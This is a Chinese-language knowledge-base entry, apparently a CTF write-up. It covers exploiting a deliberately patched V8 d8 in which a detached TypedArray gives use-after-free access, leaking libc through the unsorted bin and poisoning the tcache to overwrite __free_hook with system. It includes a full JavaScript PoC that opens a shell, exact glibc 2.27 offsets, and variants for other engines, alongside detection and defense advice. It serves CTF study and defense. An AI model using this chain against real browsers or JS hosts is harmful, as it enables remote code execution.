---
id: binary-pwn-browser-v8-detached-typedarray-uaf-tcache-free-hook-system
title: Chromium RCE 题解链：patch 删除 TypedArray EnsureAttached 检查致 detach 后 UAF，d8 纯 JS 用 unsorted bin 泄露 libc + tcache 劫持 __free_hook 执行 system
type: scenario
domain: binary
path: binary/pwn/browser
technique: v8-detached-typedarray-uaf-tcache-free-hook-system
tags:
- binary
- pwn
- browser
- v8
- ctf
- uaf
- typedarray
- glibc
- tcache
- free-hook
- libc-leak
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V995
  verified_at: '2026-11-21T20:12:05+08:00'
  notes: 已对照原文与6张图核对：patch将TypedArrayPrototypeSet两处EnsureAttached替换为RawDownCast、0x1000 detach进unsorted bin泄露libc(0x3ebca0)、tcache投毒__free_hook(0x3ed8e8)写system(本地0x4f4e0/远端0x4f440)、detach触发free(/bin/sh)拿root shell均一致；commit为题目编译基线非受影响版本，未设versions；无sources/作者/文章ID，路径合法。
url: /docs/binary/pwn/browser/binary-pwn-browser-v8-detached-typedarray-uaf-tcache-free-hook-system/
draft: false
kb_aliases:
- Chromium RCE
- tcft2020
- chromium_rce 题解
- TypedArrayPrototypeSet
- EnsureAttached 检查删除
- '%ArrayBufferDetach'
- detached buffer UAF
- d8 tcache poisoning
- __free_hook 劫持 system
---

## 一句话结论

 Chromium RCE 的题目 patch 把 `TypedArrayPrototypeSet` 中的 `typed_array::EnsureAttached(...) otherwise IsDetached` 检查替换为 `%RawDownCast<AttachedJSTypedArray>(...)`，于是被 `%ArrayBufferDetach` 释放掉 backing store 的 TypedArray 仍可经 `set`/`slice` 读写——形成稳定的 UAF 读写窗口；在 d8 中用 0x1000 的 Uint8Array 释放出 unsorted bin 读取 fd/bk 泄露 libc，再向 tcache 空闲块的 fd 写入 `__free_hook` 地址，两次 malloc 后把 `system` 写到 `__free_hook`，最后释放内容为 `/bin/sh` 的 chunk 即触发 `system('/bin/sh')` 拿到 shell。

## 原理

- **patch 语义差异**：`EnsureAttached` 在 buffer 已 detach 时走 `IsDetached` 分支抛 TypeError；换成 `%RawDownCast<AttachedJSTypedArray>` 后不再检查 attached 状态，直接按"已 attach"解释对象。`%ArrayBufferDetach` 会释放 backing store 的堆内存，但 TypedArray 对象与其元素访问路径仍存在，`set`/`slice`/下标读写都还会落到已释放的内存——UAF 读写原语。
- **调试面被裁剪**：题目 patch 同时删掉 `--allow-native-syntax` 支持（`%DebugPrint`/`%SystemBreak` 不可用），但保留并免参放开了 `%ArrayBufferDetach`。题解为方便调试在本地改回 patch 保留 `%DebugPrint`，并用 `gdb` + `%SystemBreak()`（触发 `v8::base::OS::DebugBreak()` 的 `int3`）断点观察堆。
- **分配路径决定能否命 tcache**：`new Uint8Array(0x100)` 走 calloc，不来自 tcache；大块 `new Uint8Array(0x1000)` 与 `new Uint8Array({length:n})`（题解的 `malloc(size)` 助手）走 malloc，释放后可进入 tcache/unsorted bin。
- **libc 泄露（unsorted bin）**：申请两个 0x1000 的 Uint8Array 并 detach，chunk 进入 unsorted bin；此时已释放 chunk 的 `fd`/`bk` 指向 `main_arena`。再用第三个 Uint8Array 的 `set(已释放chunk)` 把已释放内存拷进可控数组，`slice(8,16)` 读出 `bk`，减去 Ubuntu 18.04（glibc 2.27）在该路径上的偏移 `0x3ebca0` 即得 libc 基址。
- **tcache 投毒到 `__free_hook`**：glibc 2.27 的 tcache 空闲块第一个 8 字节就是 `next` 指针（无 safe-linking 编码）。申请并 detach 两个 0x300 的 Uint8Array 后，把 `free_hook` 地址写入已释放块的头部（`chunk5.set(i2l(free_hook))`），下一次 malloc 取到该块并把 tcache next 设为 `free_hook`，再下一次 malloc 即返回 `__free_hook` 所在地址；把 `system` 地址写进去完成劫持。
- **触发执行**：`__free_hook` 在每次 `free()` 时以被释放指针为参数调用。把另一块已 detach 的 chunk 内存写成 `/bin/sh\0`，再对它的 buffer 执行 detach（触发 free），等价于 `system("/bin/sh")`。
- **偏移与版本边界**：原文给出本地 `system` 偏移 0x4f4e0、远端 0x4f440，`__free_hook` 0x3ed8e8，libc 泄露偏移 0x3ebca0，均对应 Ubuntu 18.04 / glibc 2.27；glibc ≥2.32 的 tcache safe-linking、tcache double-free 检测与 glibc ≥2.34 移除 `__free_hook` 都会使该链失效或需改写。

## 触发条件

- 目标 d8/V8 为题目 patch 后的版本（可自行按 diff 在 V8 commit `f7a1932ef928c190de32dd78246f75bd4ca8778b` 上打入题目提供的 diff 补丁复现），已放开免参 `%ArrayBufferDetach`。
- 攻击者可执行任意 JS（题目即 `nc` 连 d8 提交脚本）。
- 运行环境为 glibc 2.27 类（Ubuntu 18.04），无 safe-linking；本地与远端 libc 小版本差异需相应调整 system 偏移。

## 利用步骤

1. 按题给 commit 检出 V8，打入 diff：`TypedArrayPrototypeSet` 的两处 `EnsureAttached` 被 `%RawDownCast<AttachedJSTypedArray>` 替代；编译 `x64.debug`/`x64.release` 的 d8。
2. 验证漏洞：`var a = new Uint8Array(0x1000); %ArrayBufferDetach(a.buffer);` 之后对 `a` 的 `set`/`slice` 仍可正常读写（原版抛 TypeError），证明 UAF 窗口成立。
3. 泄露 libc：两个 0x1000 数组 detach 释放进 unsorted bin → 用第三个数组 `set(第二个数组)` 读回已释放内存 → `BigUint64Array` 读 `slice(8,16)` 得 `bk` → `libc_base = bk - 0x3ebca0`。
4. 投毒 tcache：两个 0x300 数组 detach → 向已释放块首 8 字节写入 `free_hook = libc_base + 0x3ed8e8` → `malloc(0x300)` 两次，第一个拿到原块、第二个返回 `free_hook` 地址。
5. 写 `system`：`libc_base + 0x4f4e0`（本地）/`0x4f440`（远端）写入第二个 malloc 返回的数组；同时把第一个块内存写成 `/bin/sh\0`。
6. 触发：`%ArrayBufferDetach(chunk6.buffer)` 释放 `/bin/sh` 指针，`__free_hook(system)` 被调用 → `system("/bin/sh")`，题解截图确认拿到 `uid=0(root)` shell。

## PoC

```javascript
function b2i(a){ return new BigUint64Array(a.buffer)[0]; }
function i2l(i){ return new Uint8Array(BigUint64Array.from([i]).buffer); }
function malloc(size){ var o={}; o.length=size; return new Uint8Array(o); } // 走 malloc 而非 calloc

var chunk0=new Uint8Array(0x1000), chunk1=new Uint8Array(0x1000), chunk2=new Uint8Array(0x1000);
%ArrayBufferDetach(chunk0.buffer); %ArrayBufferDetach(chunk1.buffer);
chunk2.set(chunk1);                                  // 从已释放 chunk1 读 unsorted bin
var libc_base = b2i(chunk2.slice(8,16)) - 0x3ebca0n; // glibc 2.27
var free_hook = libc_base + 0x3ed8e8n;
var system    = libc_base + 0x4f4e0n;                // 远端 0x4f440

var chunk4=new Uint8Array(0x300), chunk5=new Uint8Array(0x300);
%ArrayBufferDetach(chunk4.buffer); %ArrayBufferDetach(chunk5.buffer);
chunk5.set(i2l(free_hook));                          // tcache fd -> __free_hook
var chunk6 = malloc(0x300);
var chunk7 = malloc(0x300);
chunk7.set(i2l(system));                             // __free_hook = system
chunk6[0]=0x2f; chunk6[1]=0x62; chunk6[2]=0x69; chunk6[3]=0x6e;
chunk6[4]=0x2f; chunk6[5]=0x73; chunk6[6]=0x68; chunk6[7]=0x00; // "/bin/sh"
%ArrayBufferDetach(chunk6.buffer);                   // free("/bin/sh") -> system("/bin/sh")
```

## 变体与关联

- 与 [[binary-pwn-browser-v8-fake-array-jstypedarray-dataptr-aar-aaw]]、[[binary-pwn-browser-v8-oob-length-overwrite-bypass-elements-map-check-addrof-fakeobj]] 不同：本条无需构造 addrof/fakeobj 或伪造对象，detach 后的 TypedArray 直接提供对已释放 backing store 的读写，随后完全转换为 glibc 堆利用问题。
- 与 [[binary-pwn-browser-v8-arb-rw-libc-environ-stack-rop-mprotect-shellcode]] 的区别：后者用任意读写走 libc `environ` → 栈 ROP → mprotect；本条走 unsorted bin 泄露 + tcache 投毒 `__free_hook`，不依赖栈地址。
- 变体：同类"detach 后仍可访问"的 bug 可把 `%ArrayBufferDetach` 换成正常 `ArrayBuffer.prototype` 的 transfer/detach 路径；若目标 glibc ≥2.32 需对 tcache fd 做 safe-linking 编码（`fd ^ (chunk_addr >> 12)`），≥2.34 需改投 `__malloc_hook` 之外的目标（如 `_IO_list_all`/exit handler）。
- 该手法同样适用于任何暴露"detach 后 backing store 未失效"缺陷的 JS 引擎/宿主（J2V8、Node 宿主嵌入等），前提是能获得高质量堆布局。

## 检测与防御

- **代码/补丁审计**：审查 `.tq`/builtins 中一切把 `EnsureAttached(...) otherwise IsDetached` 改为裸 cast 的改动；detach 路径必须在访问前重新校验 attached 状态，或直接把 backing store 置空使后续访问抛错。
- **利用面检测（分析样本时）**：JS 中出现 `%ArrayBufferDetach`/`structuredClone` 后继续对同一 TypedArray 做 `set/slice`，以及 BigUint64Array 读堆元数据、异常 malloc 次数等模式；`__free_hook`/tcache 相关地址常量（0x3ed8e8、0x3ebca0）可作为 CTF 题特征。
- **环境加固**：使用带 safe-linking 的 glibc（≥2.32）与移除 `__free_hook` 的 glibc（≥2.34）；对题目二进制启用 tcache double-free 检测与 ASLR；线上 d8 不应暴露给不可信输入。
- 对防守方（CTF 出题/引擎开发）：patch 应保持 `EnsureAttached` 语义或改为 `%AbortJS`，不能以 RawDownCast 跳过 attach 校验。
